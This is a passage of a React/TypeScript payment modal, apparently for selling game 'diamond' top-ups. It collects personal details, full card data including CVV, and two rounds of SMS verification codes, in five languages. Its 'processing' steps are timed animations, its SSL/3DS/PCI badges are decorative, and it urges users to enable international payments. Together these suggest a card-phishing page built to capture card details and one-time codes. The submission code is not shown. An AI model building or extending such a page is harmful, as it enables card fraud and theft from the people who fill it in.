'use client';

import { useState, useEffect, useRef } from 'react';
import { DiamondPackage, formatPrice } from '@/lib/packages';
import { useGeo } from './GeoProvider';

/* ══════════════════════════════════════════
   COUNTRIES
══════════════════════════════════════════ */
const COUNTRIES = [
  { code: 'DZ', ar: 'الجزائر', en: 'Algeria', fr: 'Algérie', es: 'Argelia', pt: 'Argélia' },
  { code: 'MA', ar: 'المغرب', en: 'Morocco', fr: 'Maroc', es: 'Marruecos', pt: 'Marrocos' },
  { code: 'TN', ar: 'تونس', en: 'Tunisia', fr: 'Tunisie', es: 'Túnez', pt: 'Tunísia' },
  { code: 'EG', ar: 'مصر', en: 'Egypt', fr: 'Égypte', es: 'Egipto', pt: 'Egito' },
  { code: 'SA', ar: 'السعودية', en: 'Saudi Arabia', fr: 'Arabie Saoudite', es: 'Arabia Saudita', pt: 'Arábia Saudita' },
  { code: 'AE', ar: 'الإمارات', en: 'UAE', fr: 'Émirats Arabes Unis', es: 'Emiratos Árabes', pt: 'Emirados Árabes Unidos' },
  { code: 'KW', ar: 'الكويت', en: 'Kuwait', fr: 'Koweït', es: 'Kuwait', pt: 'Kuwait' },
  { code: 'QA', ar: 'قطر', en: 'Qatar', fr: 'Qatar', es: 'Catar', pt: 'Catar' },
  { code: 'IQ', ar: 'العراق', en: 'Iraq', fr: 'Irak', es: 'Irak', pt: 'Iraque' },
  { code: 'JO', ar: 'الأردن', en: 'Jordan', fr: 'Jordanie', es: 'Jordania', pt: 'Jordânia' },
  { code: 'LB', ar: 'لبنان', en: 'Lebanon', fr: 'Liban', es: 'Líbano', pt: 'Líbano' },
  { code: 'LY', ar: 'ليبيا', en: 'Libya', fr: 'Libye', es: 'Libia', pt: 'Líbia' },
  { code: 'SD', ar: 'السودان', en: 'Sudan', fr: 'Soudan', es: 'Sudán', pt: 'Sudão' },
  { code: 'FR', ar: 'فرنسا', en: 'France', fr: 'France', es: 'Francia', pt: 'França' },
  { code: 'BE', ar: 'بلجيكا', en: 'Belgium', fr: 'Belgique', es: 'Bélgica', pt: 'Bélgica' },
  { code: 'CH', ar: 'سويسرا', en: 'Switzerland', fr: 'Suisse', es: 'Suiza', pt: 'Suíça' },
  { code: 'SN', ar: 'السنغال', en: 'Senegal', fr: 'Sénégal', es: 'Senegal', pt: 'Senegal' },
  { code: 'CI', ar: 'ساحل العاج', en: "Côte d'Ivoire", fr: "Côte d'Ivoire", es: 'Costa de Marfil', pt: 'Costa do Marfim' },
  { code: 'CM', ar: 'الكاميرون', en: 'Cameroon', fr: 'Cameroun', es: 'Camerún', pt: 'Camarões' },
  { code: 'NG', ar: 'نيجيريا', en: 'Nigeria', fr: 'Nigéria', es: 'Nigeria', pt: 'Nigéria' },
  { code: 'GH', ar: 'غانا', en: 'Ghana', fr: 'Ghana', es: 'Ghana', pt: 'Gana' },
  { code: 'ZA', ar: 'جنوب أفريقيا', en: 'South Africa', fr: 'Afrique du Sud', es: 'Sudáfrica', pt: 'África do Sul' },
  { code: 'KE', ar: 'كينيا', en: 'Kenya', fr: 'Kenya', es: 'Kenia', pt: 'Quênia' },
  { code: 'GB', ar: 'المملكة المتحدة', en: 'United Kingdom', fr: 'Royaume-Uni', es: 'Reino Unido', pt: 'Reino Unido' },
  { code: 'DE', ar: 'ألمانيا', en: 'Germany', fr: 'Allemagne', es: 'Alemania', pt: 'Alemanha' },
  { code: 'IT', ar: 'إيطاليا', en: 'Italy', fr: 'Italie', es: 'Italia', pt: 'Itália' },
  { code: 'ES', ar: 'إسبانيا', en: 'Spain', fr: 'Espagne', es: 'España', pt: 'Espanha' },
  { code: 'PT', ar: 'البرتغال', en: 'Portugal', fr: 'Portugal', es: 'Portugal', pt: 'Portugal' },
  { code: 'NL', ar: 'هولندا', en: 'Netherlands', fr: 'Pays-Bas', es: 'Países Bajos', pt: 'Países Baixos' },
  { code: 'RU', ar: 'روسيا', en: 'Russia', fr: 'Russie', es: 'Rusia', pt: 'Rússia' },
  { code: 'TR', ar: 'تركيا', en: 'Turkey', fr: 'Turquie', es: 'Turquía', pt: 'Turquia' },
  { code: 'US', ar: 'الولايات المتحدة', en: 'United States', fr: 'États-Unis', es: 'Estados Unidos', pt: 'Estados Unidos' },
  { code: 'CA', ar: 'كندا', en: 'Canada', fr: 'Canada', es: 'Canadá', pt: 'Canadá' },
  { code: 'MX', ar: 'المكسيك', en: 'Mexico', fr: 'Mexique', es: 'México', pt: 'México' },
  { code: 'BR', ar: 'البرازيل', en: 'Brazil', fr: 'Brésil', es: 'Brasil', pt: 'Brasil' },
  { code: 'AR', ar: 'الأرجنتين', en: 'Argentina', fr: 'Argentine', es: 'Argentina', pt: 'Argentina' },
  { code: 'CO', ar: 'كولومبيا', en: 'Colombia', fr: 'Colombie', es: 'Colombia', pt: 'Colômbia' },
  { code: 'CL', ar: 'تشيلي', en: 'Chile', fr: 'Chili', es: 'Chile', pt: 'Chile' },
  { code: 'PE', ar: 'بيرو', en: 'Peru', fr: 'Pérou', es: 'Perú', pt: 'Peru' },
  { code: 'IN', ar: 'الهند', en: 'India', fr: 'Inde', es: 'India', pt: 'Índia' },
  { code: 'PK', ar: 'باكستان', en: 'Pakistan', fr: 'Pakistan', es: 'Pakistán', pt: 'Paquistão' },
  { code: 'ID', ar: 'إندونيسيا', en: 'Indonesia', fr: 'Indonésie', es: 'Indonesia', pt: 'Indonésia' },
  { code: 'PH', ar: 'الفلبين', en: 'Philippines', fr: 'Philippines', es: 'Filipinas', pt: 'Filipinas' },
  { code: 'MY', ar: 'ماليزيا', en: 'Malaysia', fr: 'Malaisie', es: 'Malasia', pt: 'Malásia' },
  { code: 'TH', ar: 'تايلاند', en: 'Thailand', fr: 'Thaïlande', es: 'Tailandia', pt: 'Tailândia' },
  { code: 'AU', ar: 'أستراليا', en: 'Australia', fr: 'Australie', es: 'Australia', pt: 'Austrália' },
];

/* ══════════════════════════════════════════
   CARD UTILS
══════════════════════════════════════════ */
function detectCardType(n: string) {
  const v = n.replace(/\s/g, '');
  if (/^4/.test(v)) return 'visa';
  if (/^5[1-5]/.test(v) || /^2[2-7]/.test(v)) return 'mastercard';
  if (/^3[47]/.test(v)) return 'amex';
  return 'generic';
}

function formatCardNumber(value: string) {
  const v = value.replace(/\D/g, '').substring(0, 16);
  const parts: string[] = [];
  for (let i = 0; i < v.length; i += 4) parts.push(v.slice(i, i + 4));
  return parts.join(' ');
}

function formatExpiry(value: string) {
  const v = value.replace(/\D/g, '').substring(0, 4);
  if (v.length > 2) return v.slice(0, 2) + '/' + v.slice(2);
  return v;
}

/** Luhn algorithm — industry-standard card number check */
function luhnCheck(num: string): boolean {
  const digits = num.replace(/\s/g, '');
  if (!/^\d{13,19}$/.test(digits)) return false;
  let sum = 0;
  let isEven = false;
  for (let i = digits.length - 1; i >= 0; i--) {
    let d = parseInt(digits[i], 10);
    if (isEven) { d *= 2; if (d > 9) d -= 9; }
    sum += d;
    isEven = !isEven;
  }
  return sum % 10 === 0;
}

/** Returns true if expiry MM/YY is valid and not expired */
function validateExpiry(expiry: string): boolean {
  const parts = expiry.split('/');
  if (parts.length !== 2 || parts[0].length !== 2 || parts[1].length !== 2) return false;
  const month = parseInt(parts[0], 10);
  const year  = parseInt('20' + parts[1], 10);
  if (month < 1 || month > 12) return false;
  const now = new Date();
  const exp = new Date(year, month - 1, 1);
  const cur = new Date(now.getFullYear(), now.getMonth(), 1);
  return exp >= cur;
}

/* ══════════════════════════════════════════
   LABELS
══════════════════════════════════════════ */
const LABELS = {
  ar: {
    title: 'إتمام عملية الدفع', stepPersonal: 'البيانات الشخصية', stepCard: 'البطاقة', stepOtp: 'التحقق',
    fullName: 'الاسم الكامل', fullNamePh: 'أدخل اسمك الكامل', email: 'البريد الإلكتروني', emailPh: 'example@email.com',
    phone: 'رقم الهاتف', phonePh: '+213 XXX XXX XXX', country: 'الدولة', countryPh: 'اختر دولتك',
    next: 'التالي ←', back: '→ رجوع', cardNumber: 'رقم البطاقة', cardHolder: 'اسم حامل البطاقة',
    cardHolderPh: 'كما هو مكتوب على البطاقة', expiry: 'تاريخ الانتهاء', cvv: 'رمز CVV',
    pay: 'تأكيد الدفع', summary: 'ملخص الطلب', secure: 'دفع آمن ومشفر 🔒',
    processingTitle: 'جارٍ معالجة الدفع...', processingMsg: 'الرجاء الانتظار، لا تغلق هذه الصفحة',
    otpTitle: 'تأكيد هويتك', otpDesc: 'تم إرسال رمز التحقق إلى رقم هاتفك', otpDesc2: 'سيصلك الرمز عبر رسالة SMS خلال لحظات',
    otpLabel: 'رمز التحقق', otpVerify: 'تحقق وأكمل الطلب', otpWrong: 'الرمز غير صحيح، المحاولات المتبقية:',
    otpSuccess: 'تم التحقق بنجاح! 🎉', resend: 'طلب رمز جديد', resendIn: 'طلب رمز جديد بعد',
    doneTitle: 'تم التأكيد! 🎉',
    errCardNum: 'رقم البطاقة غير صحيح', errCardNumLuhn: 'رقم البطاقة غير صالح، يرجى التحقق منه',
    errHolder: 'أدخل اسم حامل البطاقة', errExpiry: 'تاريخ انتهاء غير صحيح', errExpired: 'انتهت صلاحية البطاقة',
    errCvv: 'رمز CVV غير صحيح',
    proc0: 'التحقق من بيانات البطاقة...', proc1: 'الاتصال بشبكة الدفع...', proc2: 'تشفير المعاملة...', proc3: 'التحقق من الهوية...',
    intlPaymentNoticeTitle: 'تنبيه هام قبل إدخال بيانات البطاقة',
    intlPaymentNotice: 'يجب عليك التأكد من تفعيل خاصية "الدفع الدولي / الشراء عبر الإنترنت" على بطاقتك البنكية قبل إتمام هذه العملية، وإلا فقد تفشل عملية الدفع. يمكنك تفعيلها بسهولة عبر تطبيق البنك الخاص بك أو بالاتصال بخدمة عملاء البنك.',
  },
  en: {
    title: 'Complete Payment', stepPersonal: 'Personal Info', stepCard: 'Card', stepOtp: 'Verify',
    fullName: 'Full Name', fullNamePh: 'Enter your full name', email: 'Email Address', emailPh: 'example@email.com',
    phone: 'Phone Number', phonePh: '+1 XXX XXX XXXX', country: 'Country', countryPh: 'Select your country',
    next: 'Next →', back: '← Back', cardNumber: 'Card Number', cardHolder: 'Card Holder Name',
    cardHolderPh: 'As printed on card', expiry: 'Expiry Date', cvv: 'CVV',
    pay: 'Confirm Payment', summary: 'Order Summary', secure: 'Secure encrypted payment 🔒',
    processingTitle: 'Processing payment...', processingMsg: "Please wait, don't close this page",
    otpTitle: 'Verify Your Identity', otpDesc: 'A verification code was sent to your phone', otpDesc2: 'You will receive it via SMS shortly',
    otpLabel: 'Verification Code', otpVerify: 'Verify & Complete Order', otpWrong: 'Wrong code. Attempts left:',
    otpSuccess: 'Verified successfully! 🎉', resend: 'Request new code', resendIn: 'Request new code in',
    doneTitle: 'Confirmed! 🎉',
    errCardNum: 'Invalid card number', errCardNumLuhn: 'Card number is invalid, please check it',
    errHolder: 'Enter card holder name', errExpiry: 'Invalid expiry date', errExpired: 'Card has expired',
    errCvv: 'Invalid CVV code',
    proc0: 'Verifying card details...', proc1: 'Connecting to payment network...', proc2: 'Encrypting transaction...', proc3: 'Identity verification...',
    intlPaymentNoticeTitle: 'Important notice before entering your card details',
    intlPaymentNotice: 'Please make sure "International Payments / Online Purchases" is enabled on your bank card before proceeding, otherwise the payment may fail. You can enable it easily via your bank\'s app or by contacting customer support.',
  },
  fr: {
    title: 'Finaliser le Paiement', stepPersonal: 'Infos Perso', stepCard: 'Carte', stepOtp: 'Vérifier',
    fullName: 'Nom Complet', fullNamePh: 'Entrez votre nom complet', email: 'Adresse Email', emailPh: 'exemple@email.com',
    phone: 'Téléphone', phonePh: '+33 X XX XX XX XX', country: 'Pays', countryPh: 'Sélectionnez votre pays',
    next: 'Suivant →', back: '← Retour', cardNumber: 'Numéro de Carte', cardHolder: 'Nom du Titulaire',
    cardHolderPh: 'Comme sur la carte', expiry: "Date d'Expiration", cvv: 'CVV',
    pay: 'Confirmer le Paiement', summary: 'Résumé', secure: 'Paiement sécurisé chiffré 🔒',
    processingTitle: 'Traitement en cours...', processingMsg: 'Veuillez patienter, ne fermez pas cette page',
    otpTitle: 'Vérifiez votre identité', otpDesc: 'Un code de vérification a été envoyé à votre téléphone', otpDesc2: 'Vous le recevrez par SMS sous peu',
    otpLabel: 'Code de Vérification', otpVerify: 'Vérifier et Compléter', otpWrong: 'Code incorrect. Tentatives restantes:',
    otpSuccess: 'Vérifié avec succès! 🎉', resend: 'Demander un nouveau code', resendIn: 'Nouveau code dans',
    doneTitle: 'Confirmé! 🎉',
    errCardNum: 'Numéro de carte invalide', errCardNumLuhn: 'Numéro de carte invalide, veuillez vérifier',
    errHolder: 'Entrez le nom du titulaire', errExpiry: "Date d'expiration invalide", errExpired: 'La carte est expirée',
    errCvv: 'Code CVV invalide',
    proc0: 'Vérification des données...', proc1: 'Connexion au réseau...', proc2: 'Chiffrement...', proc3: "Vérification d'identité...",
    intlPaymentNoticeTitle: 'Avis important avant de saisir les informations de votre carte',
    intlPaymentNotice: 'Veuillez vous assurer que le "paiement international / achats en ligne" est activé sur votre carte bancaire avant de continuer, sinon le paiement risque d\'échouer. Vous pouvez l\'activer facilement via l\'application de votre banque ou en contactant le service client.',
  },
  es: {
    title: 'Completar Pago', stepPersonal: 'Datos', stepCard: 'Tarjeta', stepOtp: 'Verificar',
    fullName: 'Nombre Completo', fullNamePh: 'Ingresa tu nombre completo', email: 'Correo Electrónico', emailPh: 'ejemplo@email.com',
    phone: 'Teléfono', phonePh: '+54 XXX XXX XXXX', country: 'País', countryPh: 'Selecciona tu país',
    next: 'Siguiente →', back: '← Volver', cardNumber: 'Número de Tarjeta', cardHolder: 'Nombre del Titular',
    cardHolderPh: 'Como aparece en la tarjeta', expiry: 'Fecha de Vencimiento', cvv: 'CVV',
    pay: 'Pagar Ahora', summary: 'Resumen', secure: 'Pago seguro y cifrado 🔒',
    processingTitle: 'Procesando pago...', processingMsg: 'Por favor espera, no cierres esta página',
    otpTitle: 'Verifica tu Identidad', otpDesc: 'Se envió un código de verificación a tu teléfono', otpDesc2: 'Lo recibirás por SMS en breve',
    otpLabel: 'Código de Verificación', otpVerify: 'Verificar y Completar', otpWrong: 'Código incorrecto. Intentos restantes:',
    otpSuccess: '¡Verificado con éxito! 🎉', resend: 'Solicitar nuevo código', resendIn: 'Nuevo código en',
    doneTitle: '¡Confirmado! 🎉',
    errCardNum: 'Número de tarjeta inválido', errCardNumLuhn: 'Número de tarjeta inválido, verifícalo',
    errHolder: 'Ingresa el nombre del titular', errExpiry: 'Fecha de vencimiento inválida', errExpired: 'La tarjeta ha expirado',
    errCvv: 'Código CVV inválido',
    proc0: 'Verificando datos...', proc1: 'Conectando a la red...', proc2: 'Cifrando transacción...', proc3: 'Verificación de identidad...',
    intlPaymentNoticeTitle: 'Aviso importante antes de ingresar los datos de tu tarjeta',
    intlPaymentNotice: 'Asegúrate de tener activada la opción de "Pago internacional / Compras en línea" en tu tarjeta bancaria antes de continuar, de lo contrario el pago podría fallar. Puedes activarla fácilmente desde la app de tu banco o contactando al servicio al cliente.',
  },
  pt: {
    title: 'Finalizar Pagamento', stepPersonal: 'Dados Pessoais', stepCard: 'Cartão', stepOtp: 'Verificar',
    fullName: 'Nome Completo', fullNamePh: 'Digite seu nome completo', email: 'E-mail', emailPh: 'exemplo@email.com',
    phone: 'Telefone', phonePh: '+55 XX XXXXX XXXX', country: 'País', countryPh: 'Selecione seu país',
    next: 'Próximo →', back: '← Voltar', cardNumber: 'Número do Cartão', cardHolder: 'Nome do Titular',
    cardHolderPh: 'Como aparece no cartão', expiry: 'Data de Validade', cvv: 'CVV',
    pay: 'Confirmar Pagamento', summary: 'Resumo do Pedido', secure: 'Pagamento seguro e criptografado 🔒',
    processingTitle: 'Processando pagamento...', processingMsg: 'Por favor, aguarde e não feche esta página',
    otpTitle: 'Confirme sua Identidade', otpDesc: 'Um código de verificação foi enviado para o seu celular', otpDesc2: 'Você vai recebê-lo por SMS em instantes',
    otpLabel: 'Código de Verificação', otpVerify: 'Verificar e Concluir Pedido', otpWrong: 'Código incorreto. Tentativas restantes:',
    otpSuccess: 'Verificado com sucesso! 🎉', resend: 'Solicitar novo código', resendIn: 'Novo código em',
    doneTitle: 'Confirmado! 🎉',
    errCardNum: 'Número do cartão inválido', errCardNumLuhn: 'Número do cartão inválido, por favor confira',
    errHolder: 'Digite o nome do titular', errExpiry: 'Data de validade inválida', errExpired: 'O cartão está vencido',
    errCvv: 'Código CVV inválido',
    proc0: 'Verificando dados do cartão...', proc1: 'Conectando à rede de pagamento...', proc2: 'Criptografando a transação...', proc3: 'Verificação de identidade...',
    intlPaymentNoticeTitle: 'Aviso importante antes de inserir os dados do seu cartão',
    intlPaymentNotice: 'Certifique-se de que a opção "Pagamentos internacionais / Compras on-line" esteja habilitada no seu cartão antes de continuar, caso contrário o pagamento poderá falhar. Você pode habilitá-la facilmente pelo aplicativo do seu banco ou entrando em contato com a central de atendimento.',
  },
};

/* ══════════════════════════════════════════
   FIELD STATUS TYPE
══════════════════════════════════════════ */
type FieldState = 'idle' | 'valid' | 'error';

function fieldBorder(state: FieldState) {
  if (state === 'valid') return 'border-green-500/60 focus:border-green-500 focus:ring-green-500/20';
  if (state === 'error') return 'border-red-500/60 focus:border-red-500 focus:ring-red-500/20';
  return 'border-[#1F1F24] focus:border-[#F5A623]/50 focus:ring-[#F5A623]/20';
}

function FieldIcon({ state }: { state: FieldState }) {
  if (state === 'valid') return (
    <span className="absolute right-3 top-1/2 -translate-y-1/2 text-green-500 pointer-events-none">
      <svg className="w-4 h-4" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2.5">
        <path strokeLinecap="round" strokeLinejoin="round" d="M5 13l4 4L19 7" />
      </svg>
    </span>
  );
  if (state === 'error') return (
    <span className="absolute right-3 top-1/2 -translate-y-1/2 text-red-500 pointer-events-none">
      <svg className="w-4 h-4" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2.5">
        <path strokeLinecap="round" strokeLinejoin="round" d="M6 18L18 6M6 6l12 12" />
      </svg>
    </span>
  );
  return null;
}

/* ══════════════════════════════════════════
   OTP INPUT
══════════════════════════════════════════ */
function OtpInput({ value, onChange, disabled }: { value: string; onChange: (v: string) => void; disabled?: boolean }) {
  return (
    <input
      type="text"
      inputMode="text"
      autoComplete="one-time-code"
      value={value}
      disabled={disabled}
      onChange={e => onChange(e.target.value.toUpperCase())}
      placeholder=""
      dir="ltr"
      className={`w-full h-16 text-center text-3xl font-bold tracking-[0.35em] rounded-2xl border transition-all bg-[#1A1A1F] text-[#E8E4DE] placeholder-[#A8A298]/30 outline-none ${value ? 'border-[#F5A623] shadow-[0_0_18px_rgba(245,166,35,0.25)]' : 'border-[#1F1F24] focus:border-[#F5A623]/60'} ${disabled ? 'opacity-50 cursor-not-allowed' : 'cursor-text'}`}
    />
  );
}

function useCountdown(seconds: number, trigger: number) {
  const [remaining, setRemaining] = useState(seconds);
  useEffect(() => {
    if (trigger === 0) return;
    setRemaining(seconds);
    const t = setInterval(() => setRemaining(r => Math.max(0, r - 1)), 1000);
    return () => clearInterval(t);
  }, [trigger, seconds]);
  return remaining;
}

function useOtpEntryTimer(seconds: number, trigger: number) {
  const [remaining, setRemaining] = useState(seconds);
  useEffect(() => {
    if (trigger === 0) return; // لا تبدأ حتى يُفعَّل الخطوة فعلياً
    setRemaining(seconds);
    const t = setInterval(() => setRemaining(r => Math.max(0, r - 1)), 1000);
    return () => clearInterval(t);
  }, [trigger, seconds]);
  return remaining;
}

/* ══════════════════════════════════════════
   PROCESSING ANIMATION
══════════════════════════════════════════ */
function ProcessingScreen({ L }: { L: typeof LABELS['en'] }) {
  const [procStep, setProcStep] = useState(0);
  const steps = [L.proc0, L.proc1, L.proc2, L.proc3];

  useEffect(() => {
    const timings = [800, 1600, 2400];
    const timers = timings.map((delay, i) =>
      setTimeout(() => setProcStep(i + 1), delay)
    );
    return () => timers.forEach(clearTimeout);
  }, []);

  return (
    <div className="py-10 text-center">
      {/* Animated card icon */}
      <div className="relative w-20 h-20 mx-auto mb-6">
        <div className="w-20 h-20 rounded-full border-4 border-[#1F1F24] absolute" />
        <div className="w-20 h-20 rounded-full border-4 border-transparent border-t-[#F5A623] absolute animate-spin" />
        <div className="w-20 h-20 rounded-full border-4 border-transparent border-r-[#F5A623]/30 absolute animate-spin" style={{ animationDuration: '1.5s' }} />
        <div className="absolute inset-0 flex items-center justify-center">
          <svg className="w-8 h-8 text-[#F5A623]" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.5">
            <rect x="2" y="5" width="20" height="14" rx="3" />
            <path d="M2 10h20" />
            <path strokeLinecap="round" d="M6 15h4M14 15h2" />
          </svg>
        </div>
      </div>

      <h3 className="text-xl font-bold text-[#E8E4DE] mb-1">{L.processingTitle}</h3>
      <p className="text-[#A8A298] text-xs mb-6">{L.processingMsg}</p>

      {/* Steps */}
      <div className="text-left max-w-xs mx-auto space-y-2.5">
        {steps.map((s, i) => (
          <div key={i} className={`flex items-center gap-3 transition-all duration-500 ${i <= procStep ? 'opacity-100' : 'opacity-25'}`}>
            <div className={`w-5 h-5 rounded-full flex items-center justify-center shrink-0 transition-all duration-300 ${
              i < procStep  ? 'bg-green-500' :
              i === procStep ? 'bg-[#F5A623] animate-pulse' :
              'bg-[#1F1F24]'
            }`}>
              {i < procStep
                ? <svg className="w-3 h-3 text-white" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="3"><path strokeLinecap="round" strokeLinejoin="round" d="M5 13l4 4L19 7" /></svg>
                : i === procStep
                  ? <div className="w-1.5 h-1.5 rounded-full bg-black" />
                  : <div className="w-1.5 h-1.5 rounded-full bg-[#A8A298]/30" />
              }
            </div>
            <span className={`text-xs ${i < procStep ? 'text-green-400' : i === procStep ? 'text-[#F5A623]' : 'text-[#A8A298]/40'}`}>{s}</span>
          </div>
        ))}
      </div>

      {/* Security badges */}
      <div className="flex items-center justify-center gap-3 mt-8">
        {['🔒 SSL', '🛡️ 3DS', '⚡ PCI'].map(b => (
          <div key={b} className="bg-[#1A1A1F] border border-[#1F1F24] rounded-lg px-2.5 py-1 text-xs text-[#A8A298]/60 font-mono">{b}</div>
        ))}
      </div>
    </div>
  );
}

/* ══════════════════════════════════════════
   MAIN COMPONENT
══════════════════════════════════════════ */
interface PaymentModalProps {
  selectedPackage: DiamondPackage;
  playerId: string;
  onClose: () => void;
  onSuccess: () => void;
}

export default function PaymentModal({ selectedPackage, playerId, onClose, onSuccess }: PaymentModalProps) {
  const { t, currencyRate, currencySymbol, currency, language, dir } = useGeo();
  const L = LABELS[language as keyof typeof LABELS] || LABELS.en;

  type Step = 'personal' | 'card' | 'processing' | 'otp' | 'otp2' | 'done';
  const [step, setStep] = useState<Step>('personal');

  /* ── Personal fields ── */
  const [fullName, setFullName] = useState('');
  const [email, setEmail]       = useState('');
  const [phone, setPhone]       = useState('');
  const [country, setCountry]   = useState('');

  /* ── Card fields ── */
  const [cardNumber, setCardNumber] = useState('');
  const [cardHolder, setCardHolder] = useState('');
  const [cardExpiry, setCardExpiry] = useState('');
  const [cardCvv, setCvv]           = useState('');
  const [showCvv, setShowCvv]       = useState(false);
  const expiryRef = useRef<HTMLInputElement>(null);
  const cvvRef    = useRef<HTMLInputElement>(null);

  /* ── Personal field validation states ── */
  const [emailState,   setEmailState]   = useState<FieldState>('idle');
  const [phoneState,   setPhoneState]   = useState<FieldState>('idle');
  const [emailErr,     setEmailErr]     = useState('');
  const [phoneErr,     setPhoneErr]     = useState('');

  /* ── Real-time card field validation states ── */
  const [numState,    setNumState]    = useState<FieldState>('idle');
  const [holderState, setHolderState] = useState<FieldState>('idle');
  const [expiryState, setExpiryState] = useState<FieldState>('idle');
  const [cvvState,    setCvvState]    = useState<FieldState>('idle');

  /* ── Field-level error messages ── */
  const [numErr,    setNumErr]    = useState('');
  const [holderErr, setHolderErr] = useState('');
  const [expiryErr, setExpiryErr] = useState('');
  const [cvvErr,    setCvvErr]    = useState('');

  /* ── OTP ── */
  const [otpCode,       setOtpCode]       = useState('');
  const [otpError,      setOtpError]      = useState('');
  const [otpVerifying,  setOtpVerifying]  = useState(false);
  const [otpCode2,      setOtpCode2]      = useState('');
  const [otpError2,     setOtpError2]     = useState('');
  const [otpVerifying2, setOtpVerifying2] = useState(false);
  const [orderId,       setOrderId]       = useState('');

  const [resendCount,   setResendCount]   = useState(0);
  const countdown = useCountdown(60, resendCount);

  /* ── OTP entry timer: 60s countdown starts when OTP step opens ── */
  const [otpStepOpenCount,  setOtpStepOpenCount]  = useState(0);
  const [otp2StepOpenCount, setOtp2StepOpenCount] = useState(0);
  const otpEntryTimer  = useOtpEntryTimer(60, otpStepOpenCount);
  const otp2EntryTimer = useOtpEntryTimer(60, otp2StepOpenCount);

  const [error, setError] = useState('');
  const cardType = detectCardType(cardNumber);
  const isAmex   = cardType === 'amex';

  /* ── Derived: all card fields valid ── */
  const cardAllValid = numState === 'valid' && holderState === 'valid' && expiryState === 'valid' && cvvState === 'valid';

  const getCountryName = (code: string) => {
    const c = COUNTRIES.find(x => x.code === code);
    if (!c) return code;
    if (language === 'ar') return c.ar;
    if (language === 'fr') return c.fr;
    if (language === 'es') return c.es;
    if (language === 'pt') return c.pt;
    return c.en;
  };

  /* ══════════════════════════════════════
     REAL-TIME CARD VALIDATION
  ══════════════════════════════════════ */
  const validateCardNumber = (val: string) => {
    const digits = val.replace(/\s/g, '');
    if (!digits) { setNumState('idle'); setNumErr(''); return; }
    const minLen = isAmex ? 15 : 16;
    if (digits.length < minLen) { setNumState('idle'); setNumErr(''); return; } // still typing
    if (!luhnCheck(digits)) {
      setNumState('error');
      setNumErr(L.errCardNumLuhn);
    } else {
      setNumState('valid');
      setNumErr('');
      expiryRef.current?.focus();
    }
  };

  const validateHolder = (val: string) => {
    const v = val.trim();
    if (!v) { setHolderState('idle'); setHolderErr(''); return; }
    if (v.length < 2) {
      setHolderState('error');
      setHolderErr(L.errHolder);
    } else {
      setHolderState('valid');
      setHolderErr('');
    }
  };

  const validateExpiryField = (val: string) => {
    if (val.length < 5) { setExpiryState('idle'); setExpiryErr(''); return; }
    const parts = val.split('/');
    if (parts.length !== 2 || parts[0].length !== 2 || parts[1].length !== 2) {
      setExpiryState('error'); setExpiryErr(L.errExpiry); return;
    }
    if (!validateExpiry(val)) {
      setExpiryState('error'); setExpiryErr(L.errExpired);
    } else {
      setExpiryState('valid'); setExpiryErr('');
      cvvRef.current?.focus();
    }
  };

  const validateCvv = (val: string) => {
    const minLen = isAmex ? 4 : 3;
    if (!val) { setCvvState('idle'); setCvvErr(''); return; }
    if (val.length < minLen) { setCvvState('idle'); setCvvErr(''); return; }
    if (val.length === minLen) { setCvvState('valid'); setCvvErr(''); }
    else { setCvvState('error'); setCvvErr(L.errCvv); }
  };

  /* ── Update card number ── */
  const handleCardNumberChange = (raw: string) => {
    const formatted = formatCardNumber(raw);
    setCardNumber(formatted);
    validateCardNumber(formatted);
    // Reset holder validation when card type might change
    if (holderState !== 'idle') validateHolder(cardHolder);
  };

  /* ── Update expiry ── */
  const handleExpiryChange = (raw: string) => {
    const prev = cardExpiry;
    const formatted = formatExpiry(raw);
    // Auto-delete slash when backspacing
    if (prev.length === 3 && raw.length === 2) { setCardExpiry(raw.slice(0, 2)); setExpiryState('idle'); return; }
    setCardExpiry(formatted);
    validateExpiryField(formatted);
  };

  /* ══════════════════════════════════════
     PERSONAL VALIDATION
  ══════════════════════════════════════ */

  /** Email — RFC-style check */
  const validateEmail = (val: string): string => {
    if (!val.trim()) return language === 'ar' ? 'أدخل البريد الإلكتروني' : language === 'fr' ? 'Entrez votre e-mail' : language === 'es' ? 'Ingresa tu correo' : language === 'pt' ? 'Digite seu e-mail' : 'Enter your email';
    if (!/^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/.test(val.trim()))
      return language === 'ar' ? 'البريد الإلكتروني غير صحيح' : language === 'fr' ? 'Adresse e-mail invalide' : language === 'es' ? 'Correo electrónico inválido' : language === 'pt' ? 'E-mail inválido' : 'Invalid email address';
    return '';
  };

  /** Phone — international format: optional + then 6–15 digits, spaces/dashes allowed */
  const validatePhone = (val: string): string => {
    const stripped = val.replace(/[\s\-().]/g, '');
    if (!stripped) return language === 'ar' ? 'أدخل رقم الهاتف' : language === 'fr' ? 'Entrez votre téléphone' : language === 'es' ? 'Ingresa tu teléfono' : language === 'pt' ? 'Digite seu telefone' : 'Enter phone number';
    if (!/^\+?\d{6,15}$/.test(stripped))
      return language === 'ar' ? 'رقم الهاتف غير صحيح (6–15 رقماً)' : language === 'fr' ? 'Numéro invalide (6–15 chiffres)' : language === 'es' ? 'Número inválido (6–15 dígitos)' : language === 'pt' ? 'Número inválido (6–15 dígitos)' : 'Invalid phone number (6–15 digits)';
    return '';
  };

  const handleEmailChange = (val: string) => {
    setEmail(val);
    if (emailState !== 'idle') {
      const err = validateEmail(val);
      setEmailErr(err); setEmailState(err ? 'error' : 'valid');
    }
  };

  const handleEmailBlur = () => {
    const err = validateEmail(email);
    setEmailErr(err); setEmailState(err ? 'error' : email.trim() ? 'valid' : 'idle');
  };

  const handlePhoneChange = (val: string) => {
    setPhone(val);
    if (phoneState !== 'idle') {
      const err = validatePhone(val);
      setPhoneErr(err); setPhoneState(err ? 'error' : 'valid');
    }
  };

  const handlePhoneBlur = () => {
    const err = validatePhone(phone);
    setPhoneErr(err); setPhoneState(err ? 'error' : phone.trim() ? 'valid' : 'idle');
  };

  const validatePersonal = () => {
    if (!fullName.trim()) return language === 'ar' ? 'أدخل الاسم الكامل' : language === 'fr' ? 'Entrez votre nom' : language === 'es' ? 'Ingresa tu nombre' : language === 'pt' ? 'Digite seu nome' : 'Enter full name';
    const eErr = validateEmail(email);
